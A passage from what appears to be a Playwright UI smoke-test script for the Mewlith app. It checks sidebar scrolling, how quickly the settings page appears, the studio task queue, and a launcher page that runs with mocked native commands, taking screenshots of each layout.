  // 5.6.1: the middle of the sidebar scrolls; New chat stays up and Settings stays down.
  async function sidebarFits(height) {
    await page.setViewportSize({ width: 1280, height });
    const box = await page.evaluate(() => {
      const side = document.querySelector('#sidebar').getBoundingClientRect();
      const top = document.querySelector('#newChat').getBoundingClientRect();
      const help = document.querySelector('#helpLink').getBoundingClientRect();
      const scroll = document.querySelector('#sideScroll');
      return {
        sideBottom: side.bottom, sideTop: side.top, top: top.top, helpBottom: help.bottom,
        scrollable: scroll.scrollHeight > scroll.clientHeight + 4,
        virtual: document.querySelector('#convList').dataset.virtual,
        shown: document.querySelectorAll('#convList .conv').length,
      };
    });
    assert.ok(box.top >= box.sideTop - 1, `New chat stays in the sidebar at ${height}: ${JSON.stringify(box)}`);
    assert.ok(box.helpBottom <= box.sideBottom + 2, `Help stays in the sidebar at ${height}: ${JSON.stringify(box)}`);
    assert.equal(box.virtual, '1', `long chat list is virtualised at ${height}`);
    assert.ok(box.shown > 0 && box.shown < 50, `only visible chats are drawn at ${height}: ${box.shown}`);
    assert.equal(box.scrollable, true, `the middle of the sidebar scrolls at ${height}`);
    const before = await page.locator('#newChat').boundingBox();
    await page.locator('#sideScroll').evaluate(el => { el.scrollTop = el.scrollHeight; });
    await page.waitForTimeout(50);
    const after = await page.locator('#newChat').boundingBox();
    assert.ok(Math.abs(before.y - after.y) < 2, 'scrolling chats does not move New chat');
    await page.screenshot({ path: path.join(output, `sidebar-1280x${height}.png`) });
  }
  for (let i = 0; i < 50; i++) {
    const status = await page.evaluate(async (n) => {
      const response = await fetch('/api/conversations', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ title: 'Scroll chat ' + n, mode: 'chat' }),
      });
      return response.status;
    }, i);
    assert.equal(status, 200, 'could not create a chat for the scroll test');
  }
  await page.locator('#convSearch').fill('Scroll chat');
  await page.waitForFunction(() => document.querySelector('#convList').dataset.virtual === '1');
  await sidebarFits(600);
  await sidebarFits(400);
  await page.setViewportSize({ width: 390, height: 640 });
  await page.locator('#toggleSide').click();
  await page.locator('#sidebar').waitFor();
  const phone = await page.evaluate(() => {
    const side = document.querySelector('#sidebar').getBoundingClientRect();
    const help = document.querySelector('#helpLink').getBoundingClientRect();
    const top = document.querySelector('#newChat').getBoundingClientRect();
    return { side, help, top, open: document.querySelector('#app').classList.contains('side-open') };
  });
  assert.equal(phone.open, true);
  assert.ok(phone.help.bottom <= phone.side.bottom + 2 && phone.help.top >= phone.side.top, JSON.stringify(phone));
  assert.ok(phone.top.top >= phone.side.top && phone.top.bottom <= phone.help.top, 'phone layout keeps the pinned rows');
  await page.screenshot({ path: path.join(output, 'sidebar-phone.png') });
  await page.locator('#closeSide').click();

  // Settings shell paints from cache. A slow catalogue must not hold the page closed.
  await page.setViewportSize({ width: 1280, height: 800 });
  const slow = async route => { await delay(2000); try { await route.continue(); } catch { /* the check already finished */ } };
  await page.route('**/api/local**', slow);
  await page.route('**/api/settings**', slow);
  const opened = Date.now();
  await page.locator('.nav [data-page="settings"]').click();
  await page.locator('.set-nav').waitFor({ timeout: 1000 });
  const wall = Date.now() - opened;
  const shell = await page.evaluate(() => window.__mewlithSettingsShellMs);
  assert.ok(shell < 150, `settings shell render budget, measured ${shell} ms`);
  assert.ok(wall < 1000, `settings became visible in ${wall} ms while catalogue calls were delayed`);
  await page.screenshot({ path: path.join(output, 'settings-shell.png') });
  await page.unroute('**/api/local**');
  await page.unroute('**/api/settings**');
  console.log(`settings shell ${shell} ms, visible in ${wall} ms`);

  // The queue stays on screen when the studio changes, and a second task waits.
  await page.locator('.nav [data-page="documents"]').click();
  await page.locator('#dsHello').waitFor();
  await page.locator('.ds-drop').waitFor();
  await page.evaluate(() => {
    window.__queueHold = new Promise((resolve) => { window.__releaseQueue = resolve; });
    return window.mewlithQueue.enqueue({
      studio: 'documents', title: 'Summarise the draft',
      run: () => window.__queueHold,
    });
  });
  await page.evaluate(() => window.mewlithQueue.enqueue({
    studio: 'research', title: 'Check the sources',
    run: async () => 'ok',
  }));
  await page.locator('#studioQueue [data-status="running"]').waitFor();
  await page.locator('#studioQueue [data-status="queued"]').waitFor();
  await page.locator('.nav [data-page="visual"]').click();
  assert.equal(await page.locator('#studioQueue [data-status="running"]').isVisible(), true, 'switching studios keeps the running task');
  assert.match(await page.locator('#studioQueue').innerText(), /Summarise the draft/);
  await page.screenshot({ path: path.join(output, 'studio-queue.png') });
  await page.screenshot({ path: path.join(output, 'studio-visual.png') });
  await page.locator('[data-sq-cancel]').last().click();
  await page.waitForFunction(() => !document.querySelector('#studioQueue [data-status="queued"]'));
  await page.evaluate(() => window.__releaseQueue?.());
  const shots = ['sidebar-1280x600.png', 'sidebar-1280x400.png', 'sidebar-phone.png', 'settings-shell.png', 'studio-queue.png', 'studio-visual.png'];
  try {
    const artifacts = '/opt/cursor/artifacts';
    mkdirSync(artifacts, { recursive: true });
    for (const name of shots) copyFileSync(path.join(output, name), path.join(artifacts, name));
  } catch { /* the smoke directory still has the screenshots */ }

  // Serve the bundled launcher through a browser route; native commands are mocked.
  await page.setViewportSize({ width: 1200, height: 1050 });
  await page.emulateMedia({ colorScheme: 'dark', reducedMotion: 'reduce' });
  await page.route(`${base}/launcher/**`, route => {
    const file = path.basename(new URL(route.request().url()).pathname);
    route.fulfill({ body: readFileSync(path.join(root, 'apps/desktop/dist', file)), contentType: file.endsWith('.css') ? 'text/css' : file.endsWith('.js') ? 'text/javascript' : 'text/html' });
  });
  await page.addInitScript(() => {
    window.nativeInfo = { version: '5.6.0-beta.5', channel: 'Beta', windows: true, engine: null, server: '', signed_in: false };
    window.__TAURI__ = { core: { invoke: async (command, args) => {
      if (command === 'app_info') return structuredClone(window.nativeInfo);
      if (command === 'install_engine') { window.nativeInfo.engine = { version: '5.6.0b5', how: 'installed', outdated: false }; return { started: true }; }
      if (command === 'start_local') {
        (window.__startCalls = window.__startCalls || []).push(args);
        if (window.__startError && !(args && args.replaceOld)) throw window.__startError;
        return { missing: true };
      }
      return {};
    } } };
  });
  await page.goto(`${base}/launcher/index.html?home=1`);
  await page.locator('#installBtn:not([hidden])').waitFor();
  await page.locator('#username').fill('unsent-user');
  await page.locator('#password').fill('unsent-password');
  await page.locator('#showPassword').click();
  assert.equal(await page.locator('#password').getAttribute('type'), 'text');
  await page.locator('#showPassword').click();
  await page.screenshot({ path: path.join(output, 'launcher-dark.png') });
  await page.locator('#installBtn').click();
  await page.locator('#refreshBtn').click();
  assert.equal(await page.locator('#installBtn').isVisible(), false, 'installer status must refresh');
  assert.equal(await page.locator('#username').inputValue(), 'unsent-user', 'refresh must preserve credentials draft');
  await page.locator('#localBtn').click();
  assert.equal(await page.locator('#installBtn').isVisible(), true, 'missing engine must restore installation help');
  await page.emulateMedia({ colorScheme: 'light' });
  await page.screenshot({ path: path.join(output, 'launcher-light.png') });
  await page.setViewportSize({ width: 1024, height: 670 });
  const localAction = await page.locator('#localBtn').boundingBox();
  await page.screenshot({ path: path.join(output, 'launcher-laptop.png') });
  assert.ok(localAction.y + localAction.height <= 670, `local mode must be visible on a short laptop window: ${JSON.stringify(localAction)}`);
  await page.evaluate(() => { document.documentElement.dataset.chrome = 'custom'; window.__mewlithChromeBoot(); });
  await page.setViewportSize({ width: 1280, height: 820 });
  await page.locator('#amChrome').waitFor();
  const framed = await page.locator('#localBtn').boundingBox();
  assert.ok(framed && framed.y >= 40 && framed.y + framed.height <= 820, `launcher actions sit below the caption: ${JSON.stringify(framed)}`);
  await page.getByRole('button', { name: 'Menu', exact: true }).click();
  await page.getByRole('menuitem', { name: /Sign out/ }).waitFor();
  await page.keyboard.press('Escape');
  await page.emulateMedia({ colorScheme: 'dark' });
  await page.screenshot({ path: path.join(output, 'chrome-launcher-dark.png') });
  await page.emulateMedia({ colorScheme: 'light' });
  await page.screenshot({ path: path.join(output, 'chrome-launcher-light.png') });
  await page.evaluate(() => { delete document.documentElement.dataset.chrome; });
  await page.emulateMedia({ colorScheme: 'dark' });
  await page.setViewportSize({ width: 390, height: 844 });
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true);
  await page.screenshot({ path: path.join(output, 'launcher-mobile.png'), fullPage: true });
  // An engine from before the rename must never open silently: the launcher says so and offers to close it.
  await page.setViewportSize({ width: 1200, height: 1050 });
  await page.evaluate(() => {
    window.nativeInfo = { version: '5.6.2-beta.1', channel: 'Beta', windows: true, server: '', signed_in: false, mode: 'local',
      engine: { version: '5.6.2b1', how: 'installed by install.ps1', outdated: false, legacy: false }, engine_running: true,
      running: { brand: 'AutoMoto AI', version: '5.6.0', legacy: true } };
    window.__startError = 'OLD_ENGINE_RUNNING|An old engine (AutoMoto AI 5.6.0) is still running on this PC. Close it and start the new Mewlith engine?';
  });
  await page.locator('#refreshBtn').click();
  await page.locator('#replaceBtn:not([hidden])').waitFor();
  assert.match(await page.locator('#engineState').innerText(), /old engine.*AutoMoto AI 5\.6\.0.*still running/i);
  await page.locator('#localBtn').click();
  await page.locator('#note:not([hidden])').waitFor();
  assert.match(await page.locator('#note').innerText(), /Close it and start the new Mewlith engine/);
  assert.equal(await page.evaluate(() => window.__startCalls.at(-1).replaceOld), false, 'a plain start never replaces an engine');
  await page.locator('#replaceBtn').click();
  await page.waitForFunction(() => window.__startCalls.at(-1).replaceOld === true);
  await page.screenshot({ path: path.join(output, 'launcher-old-engine-running.png') });
  // an installed (not running) engine from before the rename asks for the one-click update
  await page.evaluate(() => {
    window.nativeInfo = { version: '5.6.2-beta.1', channel: 'Beta', windows: true, server: '', signed_in: false, mode: 'local',
      engine: { version: '5.6.0', how: 'installed before the Mewlith rename', outdated: true, legacy: true }, engine_running: false, running: null };
  });
  await page.locator('#refreshBtn').click();
  await page.waitForFunction(() => /before the rename/.test(document.querySelector('#engineState').textContent));
  assert.equal(await page.locator('#installBtn').isVisible(), true);
  assert.equal(await page.locator('#replaceBtn').isVisible(), false);
  assert.deepEqual(errors, [], 'no browser script errors');
  console.log('UI smoke passed: ideas, draft recovery, focus containment, themes, responsive layouts and engine refresh.');
})().catch(e => { console.error(e); process.exitCode = 1; }).finally(async () => {
  await browser?.close();
  server.kill();
  rmSync(data, { recursive: true, force: true });
});
